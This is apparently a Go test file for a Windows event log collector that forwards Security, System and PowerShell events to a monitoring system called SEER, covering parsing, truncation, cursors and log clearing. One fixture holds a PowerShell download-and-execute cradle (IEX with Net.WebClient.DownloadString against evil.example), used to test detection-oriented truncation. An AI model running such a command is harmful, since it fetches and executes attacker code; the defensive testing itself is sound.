package main

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"
)

// Rendered the way EvtRender returns it: a namespace and single quotes.
func failedLogonXML(recordID uint64, user, ip string) string {
	return fmt.Sprintf(`<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing' Guid='{54849625-5478-4994-a5ba-3e3b0328c30d}'/><EventID>4625</EventID><Version>0</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode><Keywords>0x8010000000000000</Keywords><TimeCreated SystemTime='2026-12-12T10:15:30.1234567Z'/><EventRecordID>%d</EventRecordID><Correlation/><Execution ProcessID='636' ThreadID='4120'/><Channel>Security</Channel><Computer>FINANCE-PC</Computer><Security/></System><EventData><Data Name='SubjectUserSid'>S-1-0-0</Data><Data Name='TargetUserName'>%s</Data><Data Name='Status'>0xc000006d</Data><Data Name='SubStatus'>0xc000006a</Data><Data Name='LogonType'>3</Data><Data Name='AuthenticationPackageName'>NTLM</Data><Data Name='IpAddress'>%s</Data><Data Name='IpPort'>51544</Data></EventData></Event>`, recordID, user, ip)
}

func TestBuildEventQuery(t *testing.T) {
	got := buildEventQuery([]int{4624, 4625}, 1200)
	want := "*[System[(EventID=4624 or EventID=4625) and EventRecordID>1200]]"
	if got != want {
		t.Fatalf("query = %q, want %q", got, want)
	}

	if got := buildEventQuery(nil, 7); got != "*[System[EventRecordID>7]]" {
		t.Fatalf("all-events query = %q", got)
	}

	// Too many IDs for one query: ask for everything newer and filter here.
	many := make([]int, maxQueryIDs+1)
	for i := range many {
		many[i] = i + 1
	}
	if got := buildEventQuery(many, 0); strings.Contains(got, "EventID=") {
		t.Fatalf("over-long ID list should not be put in the query: %q", got)
	}
}

func TestEventFieldsMatchTheShapeSEERReads(t *testing.T) {
	fields, recordID, err := eventFields(rawEvent{XML: failedLogonXML(9912, "alice", "203.0.113.9"), Message: "An account failed to log on."})
	if err != nil {
		t.Fatal(err)
	}

	if recordID != 9912 {
		t.Fatalf("record id = %d", recordID)
	}
	if fields["EventID"] != 4625 || fields["Channel"] != "Security" || fields["Computer"] != "FINANCE-PC" {
		t.Fatalf("system fields wrong: %+v", fields)
	}
	if fields["EventRecordID"] != "9912" || fields["TimeCreated"] != "2026-12-12T10:15:30.1234567Z" {
		t.Fatalf("record/time wrong: %+v", fields)
	}
	if fields["ProviderName"] != "Microsoft-Windows-Security-Auditing" || fields["Message"] != "An account failed to log on." {
		t.Fatalf("provider/message wrong: %+v", fields)
	}

	data := fields["EventData"].(map[string]any)
	if data["TargetUserName"] != "alice" || data["IpAddress"] != "203.0.113.9" || data["LogonType"] != "3" {
		t.Fatalf("event data wrong: %+v", data)
	}
}

func TestUserDataEventsAreFlattened(t *testing.T) {
	// System 104 "log cleared" keeps its fields in UserData.
	xmlText := `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Eventlog'/><EventID>104</EventID><TimeCreated SystemTime='2026-12-12T10:00:00Z'/><EventRecordID>55</EventRecordID><Channel>System</Channel><Computer>FINANCE-PC</Computer></System><UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'><SubjectUserName>mallory</SubjectUserName><SubjectDomainName>FINANCE</SubjectDomainName><Channel>System</Channel></LogFileCleared></UserData></Event>`

	fields, _, err := eventFields(rawEvent{XML: xmlText})
	if err != nil {
		t.Fatal(err)
	}
	data := fields["EventData"].(map[string]any)
	if data["SubjectUserName"] != "mallory" || data["SubjectDomainName"] != "FINANCE" {
		t.Fatalf("UserData not flattened: %+v", data)
	}
}

func TestUnnamedDataBecomesStringInserts(t *testing.T) {
	xmlText := `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Service Control Manager'/><EventID Qualifiers='16384'>7045</EventID><EventRecordID>8</EventRecordID><Channel>System</Channel><Computer>PC</Computer></System><EventData><Data>EvilSvc</Data><Data>C:\Users\Public\evil.exe</Data></EventData></Event>`

	fields, _, err := eventFields(rawEvent{XML: xmlText})
	if err != nil {
		t.Fatal(err)
	}
	if fields["EventID"] != 7045 {
		t.Fatalf("Qualifiers attribute broke the event ID: %v", fields["EventID"])
	}
	inserts, ok := fields["StringInserts"].([]string)
	if !ok || len(inserts) != 2 || inserts[0] != "EvilSvc" || inserts[1] != `C:\Users\Public\evil.exe` {
		t.Fatalf("string inserts wrong: %+v", fields["StringInserts"])
	}
}

func TestHugeScriptBlocksStayUnderSEERsRecordLimit(t *testing.T) {
	script := "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1'); " + strings.Repeat("A", 200*1024)
	xmlText := `<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-PowerShell'/><EventID>4104</EventID><EventRecordID>3</EventRecordID><Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>PC</Computer></System><EventData><Data Name='ScriptBlockText'>` + script + `</Data><Data Name='Path'></Data></EventData></Event>`

	record, _, _, err := eventRecord("Microsoft-Windows-PowerShell/Operational", rawEvent{XML: xmlText, Message: strings.Repeat("m", 50*1024)})
	if err != nil {
		t.Fatal(err)
	}
	if len(record.Line) > 64*1024 {
		t.Fatalf("record is %d bytes, over SEER's 64 KiB limit", len(record.Line))
	}

	var decoded map[string]any
	if err := json.Unmarshal([]byte(record.Line), &decoded); err != nil {
		t.Fatalf("record is not valid JSON: %v", err)
	}
	text := decoded["EventData"].(map[string]any)["ScriptBlockText"].(string)
	if !strings.HasPrefix(text, "IEX (New-Object Net.WebClient)") {
		t.Fatal("the start of the script, where the payload is, must be kept")
	}
}

// ---- the collector loop -------------------------------------------------

type fakeChannel struct {
	events  []string // XML, oldest first
	missing bool
	denied  bool
}

type fakeEventSource struct {
	channels map[string]*fakeChannel
	reads    int
}

func (f *fakeEventSource) Newest(name string) (uint64, error) {
	channel := f.channels[name]
	switch {
	case channel == nil || channel.missing:
		return 0, errChannelMissing
	case channel.denied:
		return 0, errAccessDenied
	case len(channel.events) == 0:
		return 0, nil
	}
	return recordNumberForTest(channel.events[len(channel.events)-1]), nil
}

func (f *fakeEventSource) Read(name, query string, max int) ([]rawEvent, error) {
	f.reads++
	channel := f.channels[name]
	if channel == nil || channel.missing {
		return nil, errChannelMissing
	}

	var after uint64
	fmt.Sscanf(query[strings.Index(query, "EventRecordID>")+len("EventRecordID>"):], "%d", &after)

	var out []rawEvent
	for _, x := range channel.events {
		if recordNumberForTest(x) > after && len(out) < max {
			out = append(out, rawEvent{XML: x})
		}
	}
	return out, nil
}

func recordNumberForTest(xmlText string) uint64 {
	var id uint64
	start := strings.Index(xmlText, "<EventRecordID>")
	fmt.Sscanf(xmlText[start+len("<EventRecordID>"):], "%d", &id)
	return id
}

func newTestCollector(t *testing.T, source *fakeEventSource, state *State) (*EventLogCollector, chan Record) {
	out := make(chan Record, 100)
	return &EventLogCollector{
		Source: source, Out: out, State: state, Status: NewStatus(), Interval: time.Millisecond,
		Channels: []EventChannel{{Name: "Security", IDs: []int{4625}}},
		cursors:  map[string]uint64{}, retryAt: map[string]time.Time{}, now: time.Now,
	}, out
}

func drain(out chan Record) []Record {
	var records []Record
	for {
		select {
		case record := <-out:
			records = append(records, record)
		default:
			return records
		}
	}
}

func TestFirstRunStartsAtTheNewestEventNotYearsOfHistory(t *testing.T) {
	source := &fakeEventSource{channels: map[string]*fakeChannel{"Security": {events: []string{
		failedLogonXML(1, "old", "198.51.100.1"), failedLogonXML(2, "old", "198.51.100.2"),
	}}}}
	state := LoadState(t.TempDir())
	collector, out := newTestCollector(t, source, state)

	collector.poll(context.Background(), collector.Channels[0])
	if got := drain(out); len(got) != 0 {
		t.Fatalf("history was sent on first run: %d events", len(got))
	}

	source.channels["Security"].events = append(source.channels["Security"].events, failedLogonXML(3, "alice", "203.0.113.9"))
	collector.poll(context.Background(), collector.Channels[0])

	got := drain(out)
	if len(got) != 1 {
		t.Fatalf("want the one new event, got %d", len(got))
	}
	if got[0].Kind != KindWindows || got[0].File != "eventlog:Security" || got[0].End != 3 || !strings.HasPrefix(got[0].ID, "w:") {
		t.Fatalf("record fields wrong: %+v", got[0])
	}
}

func TestResumesFromWhereSEERConfirmed(t *testing.T) {
	dir := t.TempDir()
	state := LoadState(dir)
	state.Reset("eventlog:Security", 0, 0)
	state.Ack("eventlog:Security", 0, 5) // SEER confirmed up to record 5
	if err := state.Save(); err != nil {
		t.Fatal(err)
	}

	var events []string
	for i := uint64(1); i <= 8; i++ {
		events = append(events, failedLogonXML(i, "u", "203.0.113.1"))
	}
	source := &fakeEventSource{channels: map[string]*fakeChannel{"Security": {events: events}}}

	collector, out := newTestCollector(t, source, LoadState(dir)) // as after a restart
	collector.poll(context.Background(), collector.Channels[0])

	got := drain(out)
	if len(got) != 3 || got[0].End != 6 || got[2].End != 8 {
		t.Fatalf("want records 6..8 after a restart, got %+v", got)
	}
}

func TestClearedLogIsReadFromTheStart(t *testing.T) {
	source := &fakeEventSource{channels: map[string]*fakeChannel{"Security": {events: []string{
		failedLogonXML(500, "u", "203.0.113.1"),
	}}}}
	state := LoadState(t.TempDir())
	collector, out := newTestCollector(t, source, state)
	collector.poll(context.Background(), collector.Channels[0]) // cursor at 500

	// Someone clears the log; numbering starts again.
	source.channels["Security"].events = []string{failedLogonXML(1, "mallory", "203.0.113.66")}
	collector.poll(context.Background(), collector.Channels[0]) // notices newest (1) < cursor (500)
	collector.poll(context.Background(), collector.Channels[0])

	got := drain(out)
	if len(got) != 1 || got[0].End != 1 {
		t.Fatalf("events after clearing were missed: %+v", got)
	}
	if position, _ := state.Get("eventlog:Security"); position.Offset != 0 {
		t.Fatalf("saved position should restart at 0, got %d", position.Offset)
	}
}

func TestMissingChannelIsRetriedLaterNotHammered(t *testing.T) {
	source := &fakeEventSource{channels: map[string]*fakeChannel{"Security": {missing: true}}}
	collector, _ := newTestCollector(t, source, LoadState(t.TempDir()))

	now := time.Date(2026, 12, 12, 10, 0, 0, 0, time.UTC)
	collector.now = func() time.Time { return now }

	collector.poll(context.Background(), collector.Channels[0])
	collector.poll(context.Background(), collector.Channels[0])
	if source.reads != 0 {
		t.Fatalf("a missing channel should not be read again straight away (reads=%d)", source.reads)
	}

	// Sysmon gets installed; after the retry delay the channel is picked up.
	source.channels["Security"] = &fakeChannel{events: []string{failedLogonXML(10, "u", "203.0.113.1")}}
	now = now.Add(missingRetryAfter + time.Second)
	collector.poll(context.Background(), collector.Channels[0])
	if _, started := collector.cursors["Security"]; !started {
		t.Fatal("channel was not picked up after it appeared")
	}
}

func TestBrokenEventDoesNotStallTheChannel(t *testing.T) {
	source := &fakeEventSource{channels: map[string]*fakeChannel{"Security": {events: []string{failedLogonXML(1, "u", "203.0.113.1")}}}}
	collector, out := newTestCollector(t, source, LoadState(t.TempDir()))
	collector.poll(context.Background(), collector.Channels[0])

	broken := "<Event><System><EventID>not-a-number</EventID><EventRecordID>2</EventRecordID></System></Event>"
	source.channels["Security"].events = append(source.channels["Security"].events, broken, failedLogonXML(3, "alice", "203.0.113.9"))

	collector.poll(context.Background(), collector.Channels[0])
	got := drain(out)
	if len(got) != 1 || got[0].End != 3 {
		t.Fatalf("the good event after a broken one must still arrive: %+v", got)
	}
	if collector.cursors["Security"] != 3 {
		t.Fatalf("cursor stuck at %d", collector.cursors["Security"])
	}
}

func TestUnwantedEventIDsAreFilteredHereToo(t *testing.T) {
	source := &fakeEventSource{channels: map[string]*fakeChannel{"Security": {}}}
	collector, out := newTestCollector(t, source, LoadState(t.TempDir()))
	collector.poll(context.Background(), collector.Channels[0])

	noise := strings.Replace(failedLogonXML(1, "u", "203.0.113.1"), "<EventID>4625</EventID>", "<EventID>5156</EventID>", 1)
	source.channels["Security"].events = []string{noise, failedLogonXML(2, "u", "203.0.113.1")}
	collector.poll(context.Background(), collector.Channels[0])

	got := drain(out)
	if len(got) != 1 || got[0].End != 2 {
		t.Fatalf("only wanted event IDs should be sent: %+v", got)
	}
}

func TestChannelsFromConfig(t *testing.T) {
	if got := channelsFromConfig(nil); len(got) != len(defaultEventChannels) {
		t.Fatal("empty config should use SEER's defaults")
	}
	got := channelsFromConfig([]string{"Application", "  ", "Microsoft-Windows-Sysmon/Operational"})
	if len(got) != 2 || got[0].Name != "Application" || len(got[0].IDs) != 0 {
		t.Fatalf("custom channels wrong: %+v", got)
	}
}
